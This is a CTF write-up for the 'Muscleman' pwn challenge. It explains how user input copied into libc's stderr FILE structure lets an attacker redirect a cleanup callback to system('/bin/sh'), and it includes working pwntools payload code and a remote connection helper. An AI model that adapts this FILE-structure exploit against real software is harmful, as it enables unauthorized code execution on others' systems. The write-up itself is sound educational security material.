
---
title: "Muscleman — Exploiting a Corrupted FILE Structure"
description: "A pwn challenge writeup exploring libc FILE structure corruption, indirect callback hijacking, ASLR bypass, and control-flow redirection through the standard I/O cleanup routine."
pubDate: 2026-12-22
category: "Binary Exploitation"
ctfName: "BackdoorCTF"
ctfYear: 2026
challengeName: "Muscleman"
difficulty: "Hard"
tags:
  - Pwn
  - Binary Exploitation
  - Linux
  - libc
  - FILE Structure
  - Memory Corruption
  - ASLR
  - GDB
  - Pwntools
draft: false
---

# Muscleman — Exploiting a Corrupted FILE Structure

## Overview

Muscleman was an interesting reminder that memory corruption does not necessarily need to occur on the stack to become exploitable.

The challenge revolves around an unusual corruption target: the `stderr` structure managed internally by libc.

The program copies user-controlled data into this structure and later triggers its processing during standard I/O cleanup. By understanding the internal behavior of the libc implementation, it becomes possible to influence an indirect callback and redirect program execution.

The objective was to turn this corruption into a control-flow hijack and obtain a shell on the remote service.

## 1. Initial Analysis

I started by examining the binary's security properties:

```bash
checksec --file=chall
```

The binary had the following protections enabled:

- Full RELRO
- Stack Canary
- NX
- PIE

These protections make traditional exploitation techniques more difficult, but they do not necessarily prevent corruption of internal libc structures.

I also inspected the provided libc to identify useful symbol offsets:

```bash
readelf -Ws libc.so | grep -E ' puts| system'
```

The relevant offsets were:

```text
puts   0x570cd
system 0x4955a
```

These offsets would later be used to calculate the libc base address and locate `system()`.

## 2. Identifying the Vulnerability

![Disassembling main function on GDB](../../assets/images/research/muscleman_1.png)

I opened the binary in GDB and inspected the instructions executed inside `main`.

The relevant sequence was:

```asm
mov    rdx, QWORD PTR [stdin]
lea    rax, [rbp-0x1010]
mov    esi, 0xff
mov    rdi, rax
call   fgets

mov    rax, QWORD PTR [stderr]
lea    rcx, [rbp-0x1010]
mov    edx, 0x100
mov    rsi, rcx
mov    rdi, rax
call   memcpy
```

In simplified C, the operations are equivalent to:

```c
fgets(buffer, 0xff, stdin);
memcpy(stderr, buffer, 0x100);
```

The important detail is the destination of the second operation.

Instead of copying data into a conventional application buffer, the program copies user-controlled bytes directly into the internal `stderr` object.

This creates an opportunity to corrupt the state of the standard I/O structure.

The input length and copy length also differ: `fgets` is limited to 255 bytes including the terminating null byte, while `memcpy` copies 256 bytes. The extra copied byte comes from the buffer's existing contents and should not automatically be assumed to be attacker-controlled.

## 3. Understanding the FILE Structure

The next step was understanding how the provided libc manages its `FILE` objects.

I inspected the `stderr` structure in GDB before and after the `memcpy` operation.

Several offsets were particularly relevant:

| Offset | Field / purpose |
|---|---|
| `0x08` | Read pointer |
| `0x10` | Read end |
| `0x28` | Write pointer |
| `0x38` | Write end |
| `0x48` | Write callback |
| `0x50` | Seek callback |
| `0x8c` | Lock state |

These offsets are specific to the libc implementation used by the challenge. They should not be treated as universal offsets for every Linux `FILE` structure.

### Investigating the cleanup routine

The most important discovery came from reverse engineering `close_file`.

Its behavior can be represented conceptually as:

```c
if (lock_state >= 0)
    __lockfile(fp);

if (fp->write_ptr != fp->write_end)
    fp->write_callback(fp, 0, 0);

if (fp->read_ptr != fp->read_end)
    fp->seek_callback(fp, fp->read_ptr - fp->read_end, 1);
```

This simplified representation helped identify the conditions that determine whether the callbacks are invoked.

Instead of targeting a return address, the exploit could influence a function pointer that libc itself later dereferences.

## 4. Understanding the Callback Invocation

The second callback was particularly interesting.

The relevant assembly eventually loads a function pointer from the corrupted structure:

```asm
mov rax, QWORD PTR [rbp+0x50]
jmp rax
```

This indirect jump provided the control-flow redirection primitive.

The analysis revealed three important conditions:

1. The read pointer and read end must differ to reach the second callback.
2. The lock state must be negative to avoid the locking path.
3. The write pointer must equal the write end to skip the first callback.

Another important detail was the calling convention.

The callback receives the `FILE` pointer as its first argument. Under the x86-64 System V ABI, this argument is passed through `rdi`.

Consequently, the contents at the beginning of the corrupted structure influence the first argument passed to the callback.

This observation connects the corrupted structure to the eventual call to `system()`.

![GDB analyzing close_file](../../assets/images/research/muscleman_2.png)

## 5. Building the Exploit

The exploit begins by calculating the libc base address from the leaked address of `puts`.

Since the supplied libc has a known symbol offset, the calculation is straightforward:

```python
libc.address = puts_leak - libc.sym["puts"]
```

Once the base address is known, the address of `system()` can be calculated:

```python
system_addr = libc.sym["system"]
```

The payload is then constructed as a byte array.

```python
payload = bytearray(254)

# Command string
payload[0:8] = b"/bin/sh\x00"

# Control read pointer conditions
payload[0x08:0x10] = p64(0x1111111111111111)
payload[0x10:0x18] = p64(0x2222222222222222)

# Skip the first callback
payload[0x28:0x30] = p64(0)
payload[0x38:0x40] = p64(0)

# Replace the seek callback
payload[0x50:0x58] = p64(system_addr)

# Avoid the locking path
payload[0x8c:0x90] = p32(0xffffffff)

payload = bytes(payload)
```

The payload manipulates the relevant fields so that the cleanup routine follows the intended execution path.

### Handling fgets constraints

One important detail was the use of `fgets`.

Unlike a raw binary input function, `fgets` stops reading when it encounters a newline character or reaches its size limit.

Therefore, the payload must be checked before transmission:

```python
assert len(payload) == 254
assert b"\n" not in payload
```

This validation prevents an unexpected newline from truncating the input.

## 6. Remote Exploitation

After validating the exploit locally, I adapted it to support both local and remote execution.

The connection helper was structured as follows:

```python
def start():
    if args.GDB:
        return gdb.debug([elf.path])

    if args.REMOTE:
        return remote("136.71.32.116", 6028)

    return process([elf.path])
```

The important part was calculating the libc base from the leak obtained during the current connection.

Because ASLR changes memory addresses between executions, a previously calculated address cannot safely be reused across independent connections.

There was also an input constraint involving the calculated `system()` address: if its packed representation contained a newline byte, the input could be truncated.

To handle this, I closed the current connection and retried with a fresh leak.

Once a suitable address was obtained, the payload was sent to the service.

The corrupted `stderr` structure was subsequently processed during cleanup, causing execution to reach the redirected callback.

The result was a shell on the remote service.

![Resolution of the challenge](../../assets/images/research/muscleman_3.png)

## 7. Exploitation Summary

The exploitation process can be summarized as follows:

1. Inspect the binary and identify its security protections.
2. Reverse engineer the vulnerable input and copy operations.
3. Identify `stderr` as the corruption target.
4. Study the relevant libc `FILE` structure fields.
5. Reverse engineer the cleanup routine and callback conditions.
6. Obtain a `puts` leak and calculate the libc base.
7. Construct a payload targeting the callback.
8. Account for `fgets` input constraints.
9. Establish a remote connection and obtain the shell.

## 8. Conclusion

What made Muscleman interesting was the use of an internal libc structure as the corruption target.

Rather than overwriting a return address or exploiting a conventional stack buffer, the challenge required understanding how the standard I/O implementation processes its internal objects during cleanup.

The most important part of the investigation was not simply finding the memory corruption primitive, but understanding how that corruption interacted with the control flow of the provided libc.

This challenge reinforced several important binary exploitation concepts:

- Internal libc structure corruption.
- Reverse engineering of standard I/O routines.
- Indirect function pointer control.
- ASLR bypass through information disclosure.
- ABI-aware argument control.
- Input constraints when exploiting binary protocols.

**Flag:** `flag{REDACTED}`
